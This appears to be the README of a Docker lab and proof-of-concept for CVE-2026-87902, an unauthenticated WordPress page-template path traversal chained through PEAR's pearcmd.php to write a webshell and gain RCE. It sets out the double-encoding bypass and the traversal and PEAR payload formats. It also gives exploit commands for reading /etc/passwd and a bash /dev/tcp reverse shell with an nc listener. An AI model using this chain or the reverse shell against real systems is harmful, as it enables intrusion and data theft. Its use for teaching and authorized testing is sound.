# CVE-2026-87902 — WordPress Page-Template Path Traversal → LFI → RCE

## Overview

**CVE-2026-87902** is an unauthenticated path traversal vulnerability in WordPress's
page-template resolution. By injecting double-encoded traversal sequences into the
`pagename` parameter, an attacker escapes the theme directory and includes arbitrary
local `.php` files — turning a Local File Inclusion (LFI) into full Remote Code
Execution (RCE).

| | Vulnerable | Fixed |
|---|---|---|
| **WordPress** | 7.0.2 | 7.1.2 |
| **Port** | 8081 | 8082 |

## Exploit Chain (Gadget Chain)

```
Path Traversal → LFI includes pearcmd.php → PEAR writes webshell → RCE
```

### Stage 1 — File Write via PEAR

The traversal makes the template loader include `pearcmd.php` (a legitimate PHP
file shipped with PEAR). The raw query string is parsed as CLI arguments
(`register_argc_argv=On`), so `config-create` serializes attacker-controlled PHP
code into a writable `.php` file.

### Stage 2 — Code Execution

A second request fetches the written PHP file directly. The embedded payload
executes with the privileges of the web-server account (`www-data`).

## Prerequisites

All four conditions must be met for the exploit to work. The `compose.yaml`
sets up the first three automatically; the fourth is created during WordPress
installation.

### 1. PEAR installed (`/usr/local/lib/php/pearcmd.php`)

PEAR (PHP Extension and Application Repository) ships with many PHP
distributions, including the official `php:*-apache` Docker images.
The file `pearcmd.php` is a CLI tool that accepts commands through `argv`.

In this exploit, **PEAR is abused as a file-write gadget**: the
`config-create` command takes a root path and an output file path.
It serializes the root path — which contains our injected PHP code —
into a valid `.php` file on disk. This turns a read-only LFI into
arbitrary file creation.

```
pearcmd.php config-create /<php_payload> /var/www/html/shell.php
```

### 2. `register_argc_argv = On` (Apache/web SAPI)

By default, PHP's CLI parses the query string into `$argc`/`$argv`, but
the web SAPI (Apache module) does **not** — unless `register_argc_argv`
is explicitly set to `On` in `php.ini`.

When enabled, PHP splits the URL query string on `+` characters and
populates `$argv`. This is what allows `pearcmd.php` — designed for CLI
use — to receive our `config-create` command through a web request:

```
GET /?+config-create+/<payload>+/output.php
                ↓ register_argc_argv=On ↓
$argv = ["", "config-create", "/<payload>", "/output.php"]
```

Without this setting, `$argv` is empty and PEAR does nothing.

### 3. `page-templates/` directory in the active theme

WordPress's template hierarchy looks for `page-{slug}.php` in the theme
directory. The path traversal injects `../` sequences into the slug to
escape the theme root:

```
page-templates/../../../../../../../usr/local/lib/php/pearcmd.php
```

For the `../` traversal to resolve, **the starting directory must actually
exist on the filesystem**. If `page-templates/` does not exist in the
active theme, the OS cannot traverse `..` from it and the include fails
silently.

The `compose.yaml` creates this directory via the entrypoint:
```bash
mkdir -p /var/www/html/wp-content/themes/twentytwentyfive/page-templates
```

### 4. At least one published page

WordPress's page-template resolution only triggers when loading a
**published page**. The exploit sends `page_id=N` in the POST body to
make WordPress enter the template resolution code path where the
`pagename` parameter (containing the traversal) is processed.

WordPress creates a "Sample Page" (id=2) during installation, which
is sufficient.

## Quick Start

```bash
# 1. Start the lab
docker compose up -d

# 2. Install WordPress on both (via browser or curl)
#    http://localhost:8081/wp-admin/install.php
#    http://localhost:8082/wp-admin/install.php

# 3. Run the exploit — RCE on vulnerable version
python3 exploit_CVE.py --url http://localhost:8081 --mode rce --cmd "whoami"
python3 exploit_CVE.py --url http://localhost:8081 --mode rce --cmd "id"
python3 exploit_CVE.py --url http://localhost:8081 --mode rce --cmd "cat /flag"

# 4. Read arbitrary files — LFI
python3 exploit_CVE.py --url http://localhost:8081 --mode read --read /flag
python3 exploit_CVE.py --url http://localhost:8081 --mode read --read /etc/passwd

# 5. Prove the fix — same exploit fails on 7.1.2
python3 exploit_CVE.py --url http://localhost:8082 --mode rce --cmd "whoami"
```

## Reverse Shell

The ultimate proof of RCE — get an interactive shell from inside the container.

**Step 1: Find the Docker host IP** (the container needs to connect back to you):

```bash
docker network inspect presentation-cve_web_vuln | grep Gateway
# Example output: "Gateway": "172.19.0.1"
```

**Step 2: Start a listener** on your machine:

```bash
nc -lvnp 4444
```

**Step 3: Send the reverse shell** (use the gateway IP, not `127.0.0.1`):

```bash
python3 exploit_CVE.py --url http://localhost:8081 --mode rce \
  --cmd "bash -c 'bash -i >& /dev/tcp/172.19.0.1/4444 0>&1 &'" --depth 7
```

**Step 4:** Switch to the `nc` terminal — you now have a shell as `www-data`:

```bash
whoami        # www-data
id            # uid=33(www-data)
cat /flag     # M2CYSEC{lfi_via_page_template_traversal}
```

> **Note:** `127.0.0.1` inside the container refers to the container itself,
> not your host. Always use the Docker gateway IP (typically `172.19.0.1`
> or `172.17.0.1`).

## Script Usage

```
python3 exploit_CVE.py [OPTIONS]

Options:
  --url URL          WordPress base URL (default: http://127.0.0.1:8081)
  -m, --mode         read | rce (default: read)
  -c, --cmd CMD      Command to execute in RCE mode (default: id)
  --read FILE        File to read in read mode (default: /flag)
  --depth N          Traversal depth (default: auto-detect)
  -v, --verbose      Show detailed HTTP requests/responses
```

## Project Structure

```
├── compose.yaml        # Docker lab (vulnerable 8081 + fixed 8082)
├── exploit_CVE.py      # Exploit PoC (LFI + RCE)
├── script_github.py    # Original read-mode script (reference)
└── README.md           # This file
```

## Double-Encoding Bypass

WordPress sanitizes the `pagename` parameter, but the traversal uses
double-encoded sequences:

| Raw | Single-encoded | Double-encoded |
|---|---|---|
| `/` | `%2F` | `%252F` |
| `.` | `%2E` | `%252E` |

PHP decodes the form body once. WordPress sees `%2F`/`%2E` and leaves them alone.
Later, `get_page_template()` decodes them again — revealing the traversal path.

## For Authorized Security Testing Only

This tool is provided for educational purposes and authorized security testing.
Do not use against systems you do not own or have explicit permission to test.

## Author

M2CYSEC Team — Advanced Security Presentation
